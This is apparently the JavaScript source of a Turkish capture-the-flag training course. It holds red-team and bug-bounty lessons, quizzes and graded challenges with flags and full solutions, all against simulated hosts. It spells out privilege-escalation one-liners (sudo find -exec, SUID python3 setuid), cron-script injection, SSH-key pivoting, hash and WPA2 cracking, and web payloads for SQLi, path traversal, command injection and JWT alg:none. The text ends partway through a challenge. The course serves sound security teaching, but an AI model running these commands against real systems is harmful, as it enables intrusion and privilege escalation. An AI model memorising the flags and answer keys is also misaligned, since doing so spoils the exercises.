/* SIBER//CTF — İLERİ SEVİYE içerik: Red Team, Bug Bounty, Mobil & Git, Blue Team */
'use strict';

const ROCKYOU_MINI=['123456','password','12345678','qwerty','123456789','12345','1234','111111','1234567','dragon','123123','baseball','abc123','football','monkey','letmein','shadow','master','696969','mustang','666666','qwertyuiop','123321','1234567890','michael','jordan','superman','harley','12345678910','hunter','trustno1','ranger','buster','thomas','robert','soccer','batman','test','pass','killer','hockey','george','charlie','andrew','michelle','love','sunshine','jessica','pepper','daniel','access','123456789a','654321','joshua','maggie','starwars','silver','william','dallas','yankees','123123123','ashley','6666666','hello','amanda','orange','biteme','freedom','computer','sexy','thunder','nicole','ginger','heather','hammer','summer','corvette','taylor','austin','1111','merlin','matthew','121212','golfer','cheese','princess','martin','chelsea','patrick','richard','diamond','yellow','bigdog','secret','asdfgh','sparky','cowboy','siber2026','gunbatimi2026','kahve2026','karaKutu2026','admin','root','toor','changeme','welcome','login','passw0rd'];

/* ================= BÖLÜM 9: RED TEAM ================= */
CHAPTERS.push({
  id:'c9',no:9,title:'Kırmızı Takım',sub:'Yetki yükseltme, iç ağ, hash & Wi-Fi',icon:'🥷',color:'var(--red)',
  brief:'İleri seviyeye hoş geldin ajan. Artık flag aramıyorsun — SİSTEM ele geçiriyorsun. Kırmızı Takım, saldırganın gözünden düşünmektir: içeri sız, yetkini yükselt, yan ağlara atla. Ve unutma: her hareketin bir izi var.',
  lessons:[
    {id:'c9l1',title:'Yetki Yükseltme: sudo, SUID, Cron',html:`
<h4>Neden root lazım?</h4>
<p>İçeri sızdığında genelde <b>düşük yetkili</b> bir kullanıcısındır (örn. <code>www-data</code>, <code>ajan</code>). Hassas dosyalar (<code>/root/flag.txt</code>, gölge parola dosyası) yalnızca root okunur. Hedef: <b>uid=0</b> olmak.</p>
<h4>Üç klasik yol — keşif sırası</h4>
<pre class="code">sudo -l                  # hangi komutları ROOT olarak çalıştırabilirim?
find / -perm -4000       # SUID dosyaları (root yetkisiyle çalışan ikililer)
crontab -l               # zamanlanmış görevler
cat /etc/crontab         # sistem cron'u — root ne çalıştırıyor?
ps aux                   # root olarak çalışan süreçler</pre>
<h4>1. sudo NOPASSWD + find (GTFOBins)</h4>
<p><code>sudo -l</code> çıktısında <code>(root) NOPASSWD: /usr/bin/find</code> görürsen: find'ın <code>-exec</code> özelliği keyfi komut çalıştırır. Root olarak çalışabilen find ile root shell açılır:</p>
<pre class="code">sudo find . -exec /bin/sh \\;
whoami    # root</pre>
<div class="co co-info"><b>MANTIK</b>sudo, komutu root olarak çalıştırır; find -exec de istediğin programı başlatır. İkisi birleşince "root olarak sh başlat" olur. GTFOBins (gtfobins.github.io) bu tür kötüye kullanımların kataloğudur.</div>
<h4>2. SUID python3</h4>
<p>SUID biti (izinlerdeki <code>s</code>, mod 4755) dosyayı <b>sahibinin yetkisiyle</b> çalıştırır. Sahibi root olan python3 SUID ise:</p>
<pre class="code">python3 -c "import os; os.setuid(0); os.system('/bin/sh')"</pre>
<h4>3. Yazılabilir cron betiği</h4>
<p>Root her dakika <code>/opt/backup.sh</code> çalıştırıyorsa ve betik <b>herkes tarafından yazılabilirse</b>: içine kendi komutunu ekle, bekle, root senin komutunu çalıştırsın.</p>
<pre class="code">echo "cat /root/flag.txt > /tmp/flag.txt" >> /opt/backup.sh
wait 60
cat /tmp/flag.txt</pre>
<div class="co co-warn"><b>NE ARAMIYORUZ?</b>Rastgele exploit, kernel sıfır-gün. Bu üç yol, gerçek iç ağ testlerinin %80'ini oluşturur: yanlış yapılandırma, zayıf izinler. Önce konfigürasyon, sonra exploit.</div>
<div class="co co-danger"><b>ETİK</b>Bu teknikler yalnızca yazılı izinli testlerde (pentest sözleşmesi, kendi lab'ın, CTF). İzinsiz yetki yükseltme suçtur.</div>`},
    {id:'c9l2',title:'Gürültü Yönetimi ve Yanal Hareket',html:`
<h4>IDS/IPS: seni dinleyen savunma</h4>
<p>Gerçek operasyonlarda ağda <b>IDS</b> (saldırı tespit), uçlarda <b>EDR</b> (davranış izleme) vardır. Agresif tarama (<code>nmap -A</code>), kaba kuvvet (<code>hydra</code>), deauth saldırısı alarm üretir. Bu oyunda <b>alarm metresi</b> var: %100'de IP banlanır ve ortam sıfırlanır.</p>
<table class="tbl"><tr><th>Komut</th><th>Gürültü</th><th>Sessiz alternatif</th></tr>
<tr><td>nmap -A / -p-</td><td>Yüksek</td><td>nmap -sS (yarı açık)</td></tr>
<tr><td>hydra (kaba kuvvet)</td><td>Çok yüksek</td><td>Ele geçen hash'i çevrimdışı kır (john)</td></tr>
<tr><td>aireplay-ng --deauth</td><td>Yüksek</td><td>wait ile pasif bekleme</td></tr>
<tr><td>ls, cat, sudo -l</td><td>Sıfır</td><td>—</td></tr></table>
<div class="co co-tip"><b>MANTIK</b>En iyi saldırı, savunmanın fark etmediğidir. Çevrimdışı kırma (john) ağa hiç dokunmaz; hydra her denemede sunucuya bağlanır. Aynı sonuç, farklı iz.</div>
<h4>Yanal Hareket (Lateral Movement)</h4>
<p>İlk makine bir <b>pivot noktasıdır</b>: iç ağdaki diğer makineler dışarıdan görünmez ama buradan erişilir. Keşif: <code>netstat</code>, <code>ls -a ~/.ssh</code>, not dosyaları.</p>
<pre class="code">ls -a /home/ajan/.ssh        # id_rsa — SSH anahtarı!
ssh -i id_rsa ajan@10.0.0.7  # parola gerekmez, anahtar yeter
smbclient //10.0.0.7/paylasim -N   # anonim SMB paylaşımı
smbclient //10.0.0.7/paylasim -N -c "get rapor.txt"</pre>
<h4>Hash kırma: john & hashcat</h4>
<p>Parola hash'leri tek yönlüdür — "çözülmez", <b>tahmin edilir</b>: sözlükteki her adayın hash'i hesaplanır, hedefle karşılaştırılır. Bu oyunda hash hesabı <b>gerçektir</b> (MD5/SHA1/SHA256/NTLM).</p>
<pre class="code">hashid hashes.txt
john --wordlist=rockyou-mini.txt hashes.txt
hashcat -m 0 -w rockyou-mini.txt hashes.txt</pre>
<p><b>Salt (tuzlama)</b>: hash'e rastgele ek veri karıştırılır → aynı parola farklı hash üretir → hazır gökkuşağı tabloları işe yaramaz. <code>$6$...</code> ile başlayan satırlar saltlıdır.</p>
<h4>Wi-Fi WPA2 mantığı</h4>
<p>WPA2'de parola havada gitmez; <b>4-Way Handshake</b> sırasında parola bilgisi taşıyan bir doğrulama yakalanır. Yakalamak için: ağı dinle (<code>airodump-ng</code>), bir istemcinin bağlanmasını bekle (veya deauth ile zorla — gürültülü!). Sonra çevrimdışı sözlük saldırısı: <code>aircrack-ng</code>.</p>`}
  ],
  quiz:[
    {q:'sudo -l çıktısında "(root) NOPASSWD: /usr/bin/find" var. En hızlı root yolu?',o:['find ile dosya aramak','sudo find . -exec /bin/sh \\;','parola tahmin etmek','kernel exploit'],a:1,w:'find -exec keyfi komut çalıştırır; sudo onu root yapar → root shell. GTFOBins klasiği.'},
    {q:'SUID biti ne yapar?',o:['Dosyayı gizler','Dosyayı sahibinin yetkisiyle çalıştırır','Dosyayı şifreler','Salt ekler'],a:1,w:'SUID (4755): çalıştırırken effective uid = dosya sahibi. Root sahibi + SUID = yetki yükseltme adayı.'},
    {q:'Aynı sonucu daha az izle elde etmek: hydra yerine?',o:['Daha hızlı hydra','Hash\'i ele geçirip çevrimdışı john ile kırmak','nmap -A','deauth'],a:1,w:'Çevrimdışı kırma ağa dokunmaz; hydra her denemede auth.log bırakır.'},
    {q:'WPA2 handshake neden yakalanır?',o:['Parola düz metin gider','Doğrulama mesajları çevrimdışı sözlük saldırısına olanak verir','Ağ şifresizdir','DNS sızdırır'],a:1,w:'Handshake, PSK doğrulaması taşır; yakalayıp çevrimdışı aday denersin (aircrack-ng).'}
  ],
  challenges:[
    {id:'c9q1',title:'Root Ol',diff:3,xp:250,flag:'SIBER{root_yetkisi_alindi}',
      story:'İçeri sızdın ama yetkin düşük. /root/flag.txt yalnızca root okunur. Üç yol var: sudo yanlış yapılandırması, SUID ikili, yazılabilir cron betiği. Alarm metresine dikkat — gürültü yapma.',
      objectives:['Yetki yükseltme yüzeyini keşfet','Root ol','/root/flag.txt oku ve gönder'],
      hints:[
        'Keşif üçlüsü: sudo -l, find / -perm -4000, cat /etc/crontab. Üç yol da bu makinede açık.',
        'sudo -l → NOPASSWD find. sudo find . -exec /bin/sh \\; → root. Alternatif: SUID python3 ile os.setuid(0).',
        'Root olduktan sonra: cat /root/flag.txt → submit. Cron yolu: echo "cat /root/flag.txt > /tmp/flag.txt" >> /opt/backup.sh && wait 60.'
      ],
      solution:`
<h4>Üç çözüm yolu</h4>
<pre class="code"># Yol 1: sudo + find (GTFOBins)
sudo -l
sudo find . -exec /bin/sh \\;
whoami
cat /root/flag.txt

# Yol 2: SUID python3
find / -perm -4000
python3 -c "import os; os.setuid(0); os.system('/bin/sh')"
cat /root/flag.txt

# Yol 3: yazılabilir cron betiği
cat /etc/crontab
ls -l /opt/backup.sh
echo "cat /root/flag.txt > /tmp/flag.txt" >> /opt/backup.sh
wait 60
cat /tmp/flag.txt</pre>
<h4>Neden işe yarıyor?</h4>
<p><b>Yol 1:</b> sudo find'ı root çalıştırır; -exec /bin/sh ile root shell doğar. <b>Yol 2:</b> SUID python3 süreçte setuid(0) çağırabilir çünkü effective uid zaten root. <b>Yol 3:</b> cron root olarak betiği çalıştırır; betiğe eklediğin satır da root yetkisiyle işler.</p>
<h4>Ne aramıyorduk?</h4>
<p>Kernel exploit, parola tahmini. Yanlış yapılandırma her zaman exploit'ten ucuzdur. Ve gürültü: hydra/nmap -A burada gereksiz alarm üretir.</p>
<div class="co co-info"><b>SAVUNMA</b>sudoers'ı kısıtla (NOPASSWD verme), SUID envanterini düzenli tara, cron betiklerini root dışı yazmaya kapat (chmod 755, sahip root).</div>
<h4>Gerçek hayatta</h4>
<p>LinPEAS/linenum.sh bu keşfi otomatikleştirir. GTFOBins katalog. HackTheBox makinelerinin çoğunda bu üç yoldan biri vardır.</p>`,
      setup(E){
        E.file('/beni_oku.txt','RED TEAM BRIFINGI\n================\nHedef: /root/flag.txt (yalnizca root okuyabilir)\nYetki yukseltme yuzeyini kesfet:\n  sudo -l\n  find / -perm -4000\n  cat /etc/crontab\nAlarm metresi aktif — gurultulu komutlardan kacin.');
        E.file('/etc/crontab','# sistem cron\n* * * * * root /opt/backup.sh\n# betik herkes tarafindan yazilabilir mi? ls -l /opt/backup.sh');
        E.file('/opt/backup.sh','#!/bin/sh\n# yedek betigi — izinler gevsek!\necho "yedek tamam" >> /var/log/backup.log');
        E.file('/var/log/cron.log','CRON[777]: (root) CMD (/opt/backup.sh)\nCRON[778]: (root) CMD (/opt/backup.sh)\nCRON[779]: (root) CMD (/opt/backup.sh)');
        E.file('/var/log/backup.log','yedek tamam\nyedek tamam\nyedek tamam');
        E.file('/usr/bin/python3','\x7fELF....python3 binary....',{suid:true,mode:0o4755});
        E.file('/root/flag.txt','ROOT BOLGESI — erisim kisitli.\nFlag: '+E.flag,{rootOnly:true});
        E.set('priv',{
          sudoList:'User ajan may run the following commands on siberctf:\n    (root) NOPASSWD: /usr/bin/find',
          sudoAllow:['find'],
          cron:{script:'/opt/backup.sh'},
          rootFiles:{'/root/flag.txt':'ROOT BOLGESI — erisim kisitli.\nFlag: '+E.flag}
        });
        E.set('noise',{level:0});
      }},
    {id:'c9q2',title:'İç Ağ: Yan Kapı',diff:3,xp:250,flag:'SIBER{ic_ag_pivot}',
      story:'İlk makine ele geçti. Burası bir pivot noktası: iç ağdaki ikinci sunucu dışarıdan görünmüyor. Notlar ve gizli dosyalar konuşacak — SSH anahtarı mı, SMB paylaşımı mı?',
      objectives:['İlk makinede iç ağ izlerini bul','İkinci sunucuya atla','Flag\'i al ve gönder'],
      hints:[
        'ls -a /home/ajan — .ssh klasörü ve not.txt var. netstat ile açık portlara bak (445 = SMB).',
        'SSH yolu: ssh -i /home/ajan/.ssh/id_rsa ajan@10.0.0.7. SMB yolu: smbclient //10.0.0.7/paylasim -N.',
        'SSH ile ikinci makinede cat /home/ajan/flag.txt. SMB ile: -c "get rapor.txt" indir, cat rapor.txt.'
      ],
      solution:`
<h4>Adım adım</h4>
<pre class="code">ls -a /home/ajan
cat /home/ajan/not.txt
ls -a /home/ajan/.ssh
ssh -i /home/ajan/.ssh/id_rsa ajan@10.0.0.7
cat /home/ajan/flag.txt
exit

# Alternatif: SMB
netstat
smbclient //10.0.0.7/paylasim -N
smbclient //10.0.0.7/paylasim -N -c "get rapor.txt"
cat rapor.txt</pre>
<h4>Mantık</h4>
<p><b>Pivot:</b> ilk makine iç ağa açılan kapıdır. <code>.ssh/id_rsa</code> özel anahtarı, parolasız erişimin anahtarıdır — bu yüzden gizli dosya avı (ls -a) bu kadar önemli. SMB'de <code>-N</code> anonim oturumdur; yanlış yapılandırılmış paylaşım dosya verir.</p>
<div class="co co-warn"><b>NE ARAMIYORUZ?</b>Parola kırma. Anahtar zaten elimizde; hydra gürültüsü gereksiz. Keşif → hazır kimlik bilgisi → sessiz geçiş.</div>
<h4>Gerçek hayatta</h4>
<p>MITRE ATT&CK: T1021 (Remote Services), T1552.004 (Private Keys). Pentest raporlarının klasiği: bir makineden bulunan anahtarla tüm iç ağa yayılmak.</p>`,
      setup(E){
        E.file('/beni_oku.txt','PIVOT BRIFINGI\nBu makine ic aga bakiyor. Diger sunucular disaridan gorunmez.\nKesif: ls -a, netstat, not dosyalari.\nHedef: ic agdaki flag.');
        E.file('/home/ajan/not.txt','IC AG NOTLARI\n- 10.0.0.7: dosya sunucusu (SSH + SMB)\n- SSH parola ile kapali, ANAHTAR ile acik\n- SMB paylasimi: paylasim (anonim acik olabilir)\n- anahtarimi .ssh altinda tutuyorum');
        E.file('/home/ajan/.ssh/id_rsa','-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA...SIMULASYON...AAA=\n-----END OPENSSH PRIVATE KEY-----');
        E.file('/home/ajan/.ssh/known_hosts','10.0.0.7 ecdsa-sha2-nistp256 AAAAE2...');
        E.set('ports','Active Internet connections\nProto  Local Address    State\n tcp   0.0.0.0:22      LISTEN\n tcp   0.0.0.0:80      LISTEN\n tcp   0.0.0.0:445     LISTEN   <-- SMB\n tcp   10.0.0.5:44322  ESTABLISHED -> 10.0.0.7:22');
        E.set('lateral',{
          ssh:{host:'10.0.0.7',user:'ajan',keyPath:'/home/ajan/.ssh/id_rsa',
            target:{host:'ic-sunucu',files:[
              {p:'/home/ajan/README.txt',d:'IC SUNUCU — dosya sunucusu\nBu makineye yalnizca ic agdan erisilir.\nFlag bu dizinde bir dosyada.'},
              {p:'/home/ajan/flag.txt',d:'Tebrikler, pivot tamamlandi.\nFlag: '+E.flag}
            ]}},
          smb:{host:'10.0.0.7',share:'paylasim',files:{
            'rapor.txt':'AYLIK RAPOR (gizli)\nFlag: '+E.flag+'\nBu paylasim anonim erisime acik — kapatilmali!',
            'toplanti.txt':'toplanti notlari: yedekler alindi.'
          }}
        });
        E.set('noise',{level:0});
      }},
    {id:'c9q3',title:'Hash Kırma Labı',diff:3,xp:250,flag:'SIBER{rockyou_kazandi}',
      story:'Bir veritabanı sızıntısından hash listesi ele geçti. Yanında şifreli bir arşiv: kasa.zip. Hash\'lerin ardındaki parola arşivin anahtarı. Sözlük saldırısı başlasın — bu kez hash hesabı GERÇEK.',
      objectives:['Hash türlerini tanı','Sözlük saldırısıyla kır','Parolayla arşivi aç ve flag\'i gönder'],
      hints:[
        'hashid hashes.txt → MD5/SHA1/NTLM ve saltlı satırları ayırt et. Sözlük: rockyou-mini.txt.',
        'john --wordlist=rockyou-mini.txt hashes.txt → kasa satırının parolası kırılır. Saltlı satır kırılamaz (neden?).',
        'unzip -p <kırılan parola> kasa.zip → kasa_cikti/flag.txt. cat ile oku, submit et.'
      ],
      solution:`
<h4>Adım adım</h4>
<pre class="code">cat hashes.txt
hashid hashes.txt
john --wordlist=rockyou-mini.txt hashes.txt
unzip -p gunbatimi2026 kasa.zip
cat /kasa_cikti/flag.txt</pre>
<h4>Mantık</h4>
<p>Hash tek yönlüdür: geri çevrilemez, ama <b>tahmin doğrulanabilir</b>. Sözlükteki her adayın MD5/SHA1/NTLM'i hesaplanır ve hedefle karşılaştırılır. Bu simülasyon gerçek hash fonksiyonlarını kullanır — bulduğu parola gerçekten o hash'i üretir.</p>
<h4>Salt dersi</h4>
<p><code>$6$...</code> satırı saltlıdır: parolaya rastgele tuz eklenip hash'lenir. Aynı parola her kullanıcıda farklı hash üretir → hazır tablolar ve toplu kırma çöker. Bu satır sözlükle kırılamaz; tuz bilinse bile maliyet artar.</p>
<div class="co co-info"><b>MANTIK</b>NTLM (Windows) tuzsuz MD4'tür — bu yüzden kurumsal ağlarda hash ele geçirmek altındır. MD5/SHA1 parola saklamak için çoktan öldü; bcrypt/argon2 kullanılır.</div>
<h4>Gerçek hayatta</h4>
<p>hashcat GPU ile saniyede milyarlarca MD5 dener. rockyou.txt (14M satır) 2009'daki bir sızıntıdan — hâlâ en etkili sözlük. Kurallar (rule) ile "password" → "Password1!" türetimi yapılır.</p>`,
      setup(E){
        const lines=[
          '# hedef hash listesi (sizinti)',
          'kasa:'+CRYPTO.md5('gunbatimi2026'),
          'webadmin:'+CRYPTO.sha1('siber2026'),
          'svc_backup:'+CRYPTO.ntlm('123456'),
          'saltli_ornek:$6$rounds=5000$xK9salt$Q7vZplaceholderHashDegeriBuradaUzuncaYazili'
        ];
        E.file('/hashes.txt',lines.join('\n'));
        E.file('/rockyou-mini.txt',ROCKYOU_MINI.join('\n'));
        E.file('/kasa.zip','PK\x03\x04....sifreli zip govdesi....',{magic:'zip',embed:{dir:'kasa_cikti',pass:'gunbatimi2026',files:{'flag.txt':'Kasa acildi. Parola hash\'ten kirildi.\nFlag: '+E.flag}}});
        E.file('/beni_oku.txt','BRIFING\nhashes.txt: sizintidan gelen hashler\nkasa.zip: parolayla korunan arsiv\nSozluk: rockyou-mini.txt\nArac: john / hashcat / hashid');
      }},
    {id:'c9q4',title:'Wi-Fi: WPA2 Handshake',diff:3,xp:250,flag:'SIBER{wpa2_handshake}',
      story:'SiberKafe\'nin Wi-Fi\'ı WPA2 ile korunuyor. Parola havada gitmez — ama 4-Way Handshake yakalanırsa çevrimdışı kırılabilir. Ağı tara, handshake yakala, sözlükle kır. Deauth gürültülüdür; sabır sessizdir.',
      objectives:['Ağları tara ve hedefi seç','Handshake yakala','PSK\'yı kır ve flag\'i al'],
      hints:[
        'airodump-ng wlan0 → ağ tablosu. İstemcisi olan WPA2 ağı hedef: SiberKafe. BSSID ve kanalı not et.',
        'airodump-ng --bssid AA:BB:CC:11:22:33 -c 6 --write capture wlan0 → handshake bekleniyor. wait 30 (sessiz) veya aireplay-ng --deauth (gürültülü).',
        'aircrack-ng capture.cap -w rockyou-mini.txt → KEY FOUND. cat /wifi_flag.txt → submit.'
      ],
      solution:`
<h4>Adım adım</h4>
<pre class="code">airodump-ng wlan0
airodump-ng --bssid AA:BB:CC:11:22:33 -c 6 --write capture wlan0
wait 30
airodump-ng --bssid AA:BB:CC:11:22:33 -c 6 --write capture wlan0
aircrack-ng capture.cap -w rockyou-mini.txt
cat /wifi_flag.txt</pre>
<h4>Mantık</h4>
<p><b>1.</b> Tarama: hangi ağlar, hangisinde istemci var? Handshake için bağlı bir istemci şart. <b>2.</b> Hedefi dinle: istemci yeniden bağlandığında 4-Way Handshake havadan geçer — yakala. <b>3.</b> Çevrimdışı kır: her sözlük adayından PMK türetilir, handshake'teki MIC ile doğrulanır. Ağ'a tek paket bile gitmez.</p>
<h4>deauth vs sabır</h4>
<p><code>aireplay-ng --deauth</code> istemciyi düşürür, yeniden bağlanmaya zorlar → handshake hemen gelir AMA kablosuz IPS bunu görür (alarm +20). <code>wait 30</code> sessizdir. Operasyon disiplini: önce sessiz yol.</p>
<div class="co co-warn"><b>NE ARAMIYORUZ?</b>WEP (çoktan kırık), WPS pin (farklı saldırı). WPA2'nin zayıf noktası protokol değil, ZAYIF PAROLADIR. Güçlü PSK + WPA3 bu saldırıyı etkisiz kılar.</div>
<h4>Gerçek hayatta</h4>
<p>airodump-ng/aircrack-ng suite, bettercap, hcxdumptool (PMKID). Bu simülasyon kavram öğretir; gerçek donanım monitor mode gerektirir. Yalnızca kendi ağında/izinli testte dene.</p>`,
      setup(E){
        E.set('wifi',{
          iface:'wlan0',
          nets:[
            {bssid:'AA:BB:CC:11:22:33',essid:'SiberKafe',ch:6,enc:'WPA2',power:-42,client:true},
            {bssid:'DD:EE:FF:44:55:66',essid:'KafeGuest',ch:1,enc:'OPEN',power:-61,client:false},
            {bssid:'11:22:33:AA:BB:CC',essid:'EvAgi_5G',ch:36,enc:'WPA2',power:-78,client:false}
          ],
          psk:'kahve2026',flag:E.flag,captured:false
        });
        E.file('/rockyou-mini.txt',ROCKYOU_MINI.join('\n'));
        E.file('/beni_oku.txt','WI-FI BRIFINGI\nHedef: SiberKafe (WPA2)\nArac: airodump-ng / aireplay-ng / aircrack-ng\nSozluk: rockyou-mini.txt\nNot: deauth gurultuludur, wait sessizdir.');
        E.set('noise',{level:0});
      }}
  ]
});

/* ================= BÖLÜM 10: BUG BOUNTY ================= */
CHAPTERS.push({
  id:'c10',no:10,title:'Bug Bounty',sub:'IDOR, JWT, traversal, enjeksiyon',icon:'🐛',color:'var(--amber)',
  brief:'Bug Bounty: izinli hedeflerde açık bul, raporla, ödül kazan. Burp Repeater mantığıyla istekleri yakala-değiştir-tekrar gönder. Her görev gerçek rapor kalıplarından geldi. Etik: sadece bu kum havuzu.',
  lessons:[
    {id:'c10l1',title:'Bounty Metodolojisi & OWASP',html:`
<h4>Bounty döngüsü</h4>
<p><b>Kapsam oku → Keşif → Hipotez → PoC → Rapor.</b> Kapsam dışı hedefe dokunmak suçtur. Bu akademide tüm hedefler yerel simülasyon.</p>
<h4>OWASP Top 10'dan bu bölümdeki açıklar</h4>
<ul>
<li><b>IDOR (A01 Broken Access Control):</b> /api/profil/1042 senin; /api/profil/1 başkasının. Sunucu "bu ID sana mı ait?" diye sormuyorsa açık var.</li>
<li><b>Mass Assignment (A08):</b> JSON'a <code>"isAdmin": true</code> ekleyince sunucu bunu modele yazıyorsa — istemci yetki alanı belirleyemez.</li>
<li><b>Path Traversal (A01):</b> <code>dosya=../../etc/passwd</code> — kök dizinin dışına kaçmak. Filtre <code>../</code> siliyorsa <code>....//</code> ile atlatılır (silince yine ../ oluşur!).</li>
<li><b>SQLi (A03):</b> <code>admin'--</code> sorguyu yorumla keser, parola kontrolü atlanır.</li>
<li><b>XSS (A03):</b> girdi HTML'e kaçışsız basılıyorsa script çalışır. Savunma: çıktı kodlama + CSP.</li>
<li><b>Command Injection (A03):</b> ping formuna <code>; cat /flag</code> — girdi shell'e ekleniyorsa komut çalışır.</li>
</ul>
<h4>Burp Repeater mantığı</h4>
<p>İsteği yakala → metodu/başlığı/gövdeyi değiştir → tekrar gönder → <b>yanıt farkını</b> karşılaştır. Bu bölümdeki 🕷️ Repeater paneli aynısını yapar. Terminalden:</p>
<pre class="code">curl -i http://hedef.local/api/profil/1042
curl -X POST --json '{"user":"ajan","isAdmin":true}' http://hedef.local/api/kayit
curl -H "Authorization: Bearer <token>" http://hedef.local/api/yonetim</pre>
<div class="co co-tip"><b>RAPOR KALİTESİ</b>Bir bulgu = başlık + etki + yeniden üretim adımları + PoC + çözüm önerisi. "IDOR ile 1 numaralı admin profili okunabiliyor" cümlesi, tek başına bir bounty raporudur.</div>`},
    {id:'c10l2',title:'JWT ve API Güvenliği',html:`
<h4>JWT anatomisi</h4>
<p><code>header.payload.imza</code> — üç base64url bölüm. Header: <code>{"alg":"HS256","typ":"JWT"}</code>. Payload: <code>{"user":"ajan","role":"user"}</code>. İmza: header+payload'ın sunucu anahtarıyla HMAC'i.</p>
<div class="co co-warn"><b>KRİTİK</b>Payload ŞİFRELİ DEĞİLDİR — herkes okur (jwt komutu). Güvenlik imzadadır: sunucu imzayı doğrulamıyorsa payload değiştirilebilir.</div>
<h4>İki klasik JWT saldırısı</h4>
<ul>
<li><b>alg:none:</b> header'daki alg "none" yapılıp imza boşaltılır. Sunucu kütüphanesi "none"u kabul ediyorsa imza kontrolü atlanır → role:admin yaz, gir.</li>
<li><b>İmza doğrulanmıyor:</b> sunucu payload'a bakıp imzayı hiç kontrol etmiyorsa, imzayı elle değiştirilmiş token da geçer.</li>
</ul>
<pre class="code">jwt eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWphbiJ9.imza
# Araç çantası > JWT paneli: payload düzenle, alg:none seç, üret
curl -H "Authorization: Bearer <yeni token>" http://hedef.local/api/yonetim</pre>
<h4>Mass Assignment</h4>
<p>Kayıt endpoint'i gelen JSON'u doğrudan veritabanı modeline yazarsa, istemci <code>isAdmin</code> gibi alanları da gönderebilir. Savunma: beyaz liste (sadece user, email, pass kabul et).</p>
<h4>IDOR testi</h4>
<p>Kimlik doğrulama (authentication) ≠ yetkilendirme (authorization). Giriş yapmış olman, /api/profil/1'i okuyabileceğin anlamına gelmez. Her nesne erişiminde sahiplik kontrolü şart.</p>`}
  ],
  quiz:[
    {q:'/api/profil/1042 → /api/profil/1 ile admin profili okunabiliyor. Açık?',o:['SQLi','IDOR (nesne düzeyinde yetki kontrolü yok)','XSS','CSRF'],a:1,w:'IDOR: nesne IDsi değiştirilince sahiplik kontrolü yapılmıyor. A01 Broken Access Control.'},
    {q:'JWT payload\'ı şifreli midir?',o:['Evet, AES ile','Hayır, base64url — herkes okur; güven imzadadır','Sadece admin okur','Hash\'lenir'],a:1,w:'Payload okunabilir; değiştirilemez olmalı (imza). İmza doğrulanmıyorsa saldırı mümkün.'},
    {q:'Filtre "../" dizilerini siliyor. Atlatma?',o:['..../','....// (silinince ../ kalır)','%2e%2e her zaman','Küçük harf'],a:1,w:'....// içinden ../ silinince geriye ../ kalır — tek geçişli filtre klasiği. Savunma: canonicalize + beyaz liste.'},
    {q:'admin\'-- SQLi girişinde -- ne yapar?',o:['Şifreyi siler','Sorgunun kalanını yorum yapar (parola kontrolü atlanır)','Tabloyu siler','Hiçbir şey'],a:1,w:'SQL\'de -- satır yorumudur. WHERE user=\'admin\'-- AND pass=... → parola koşulu yorum olur.'}
  ],
  challenges:[
    {id:'c10q1',title:'IDOR: 1042 → 1',diff:2,xp:200,flag:'SIBER{idor_yetki_kontrolu}',
      story:'Bir API seni 1042 numaralı profilinle karşılıyor. Oturum geçerli, her şey normal. Peki ya 1 numara? Sunucu "bu profil senin mi?" diye hiç sormuyor olabilir.',
      objectives:['Kendi profilini getir','ID manipülasyonu dene','Admin profilindeki flag\'i gönder'],
      hints:[
        'curl -i http://hedef.local/api/profil/1042 → kendi profilin. URL\'deki sayı bir nesne kimliği.',
        'Aynı isteği farklı ID ile gönder: curl http://hedef.local/api/profil/1 — sunucu sahiplik kontrolü yapıyor mu?',
        '1 numaralı profil admin\'e ait ve flag orada. Repeater paneliyle de deneyebilirsin.'
      ],
      solution:`
<h4>Adım adım</h4>
<pre class="code">curl -i http://hedef.local/api/profil/1042
curl http://hedef.local/api/profil/1
curl http://hedef.local/api/profil/2
submit SIBER{idor_yetki_kontrolu}</pre>
<h4>Mantık</h4>
<p>API oturumunu doğruluyor (authentication ✓) ama nesne sahipliğini doğrulamıyor (authorization ✗). ID tahmin edilebilir (sıralı sayı) → yatay yetki yükseltme. Gerçek bounty'da bu, "Broken Object Level Authorization" başlığıyla raporlanır.</p>
<h4>Ne aramıyorduk?</h4>
<p>SQLi, parola kırma. Giriş zaten geçerliydi; sorun yetki katmanında. IDOR'un tespiti tek bir ID değişikliğidir — bu yüzden bounty'nin en verimli açığıdır.</p>
<div class="co co-info"><b>SAVUNMA</b>Her nesne sorgusuna sahiplik filtresi: WHERE id=? AND owner=session.user. UUID kullan (tahmin zorlaşır ama TEK BAŞINA yetmez).</div>`,
      setup(E){
        E.web('http://hedef.local/',{body:'<html><body><h1>ProfilAPI v2</h1><p>Doküman: /api/dokuman</p></body></html>'});
        E.web('http://hedef.local/api/dokuman',{body:'API DOKUMANI\nGET /api/profil/<id> — profil getirir (oturum gerekli)\nNot: IDler sıralıdır. Test hesabınız: 1042'});
        E.web('http://hedef.local/api/profil/1042',{body:'{"id":1042,"user":"ajan","email":"ajan@siber.local","role":"user"}',headers:{'Content-Type':'application/json'}});
        E.web('http://hedef.local/api/profil/1',{body:'{"id":1,"user":"admin","email":"admin@siber.local","role":"admin","flag":"'+E.flag+'"}',headers:{'Content-Type':'application/json'}});
        E.web('http://hedef.local/api/profil/2',{body:'{"id":2,"user":"muhasebe","email":"muhasebe@siber.local","role":"user"}',headers:{'Content-Type':'application/json'}});
        E.file('/beni_oku.txt','BOUNTY BRIFINGI\nHedef: ProfilAPI\nTest hesabin: /api/profil/1042\nHipotez: nesne sahipligi kontrol edilmiyor olabilir.\nArac: curl veya 🕷️ Repeater paneli');
      }},
    {id:'c10q2',title:'Mass Assignment & JWT',diff:3,xp:250,flag:'SIBER{jwt_alg_none}',
      story:'Kayıt endpoint\'i gelen JSON\'u doğrudan modele yazıyor. Ve yönetim API\'si JWT\'ye bakıyor — ama imzayı doğruluyor mu? İki zayıflık, tek zincir: yetki alanını kendin belirle.',
      objectives:['Kayıt isteğine yetki alanı ekle','Token\'ı incele','Yönetim endpoint\'inden flag\'i al'],
      hints:[
        'curl -X POST --json \'{"user":"ajan","pass":"123"}\' http://hedef.local/api/kayit → token döner. Şimdi JSON\'a "isAdmin":true ekle.',
        'jwt <token> ile payload\'ı gör. isAdmin:true gönderince role:admin olur (Mass Assignment). Alternatif: JWT panelinde alg:none + role:admin üret.',
        'curl -H "Authorization: Bearer <admin token>" http://hedef.local/api/yonetim → flag.'
      ],
      solution:`
<h4>Adım adım</h4>
